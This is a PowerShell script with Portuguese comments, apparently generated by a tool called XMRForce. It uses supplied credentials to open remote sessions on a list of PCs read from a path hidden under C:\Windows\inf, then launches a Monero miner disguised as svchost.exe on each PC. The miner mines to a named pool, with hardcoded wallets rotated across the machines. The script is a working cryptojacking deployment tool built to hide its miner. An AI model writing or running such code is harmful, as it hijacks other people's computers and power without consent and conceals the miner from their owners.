# Script Gerado Automaticamente pelo XMRForce (GTL-AI)
# Sorteio #11 - Total de PCs configurado: 2
# Ganhadores: 2

# =============================================
# Este script requer -Creds (PSCredential) do wrapper
# As credenciais NUNCA ficam neste arquivo (vai pro Git)
# =============================================
param(
  [Parameter(Mandatory=$true)]
  [System.Management.Automation.PSCredential]$Creds
)

# =============================================
# Sessoes PSRemoting (PCs offline sao ignorados)
# =============================================
$pcList = Get-Content "C:\Windows\inf\bits\src\LST.txt"
$sessions = @()
foreach ($pc in $pcList) {
  try {
    $s = New-PSSession -ComputerName $pc -Credential $Creds -ErrorAction Stop
    $sessions += $s
    Write-Host "[OK] $pc conectado" -ForegroundColor Green
  } catch {
    Write-Host "[SKIP] $pc offline ou inacessivel" -ForegroundColor Yellow
  }
}
$totalSessions = $sessions.Count
Write-Host "Sessoes disponiveis: $totalSessions"

if ($totalSessions -eq 0) {
  Write-Host "ERRO: Nenhum PC online. Abortando." -ForegroundColor Red
  exit 1
}

# =============================================
# Carteiras sorteadas (GTL-AI)
# =============================================
$wallets = @(
  "531QPUwPfS184sLJxiqKibeHeT6WH6pXRerAnJpTPbj8VqvwysrKygDPtLsjy2uSqSJFubnMehSoDibEXQCHTrExSSHqgkL",
  "47uKYMApFARJdiiGdF143X4WZ254DK5vWjdS2CVT6Y83eiXNEeY1W4yeGqwvHF9UCRUJzycFhtVuV5FgfTrwGaDoUR7hXHC"
)

# =============================================
# Distribuicao de hashrate (rodizio entre as carteiras)
# =============================================
for ($i = 0; $i -lt $totalSessions; $i++) {
  $wallet = $wallets[$i % $wallets.Count]
  Write-Host "PC #$($i+1) -> wallet $($i % $wallets.Count + 1)/$($wallets.Count)" -ForegroundColor Cyan
  Invoke-Command -Session $sessions[$i] -ScriptBlock {
    param($w)
    Start-Process "C:\Users\tecnico\Documents\Deploy\svchost.exe" -ArgumentList "-o pool.xmrforce.com:13333 -u $w -k --rig-id GTL-AI -t 4" -NoNewWindow
  } -ArgumentList $wallet
}

# =============================================
# Encerrar sessoes ao final
# =============================================
Remove-PSSession $sessions
Write-Host "Sessoes encerradas."
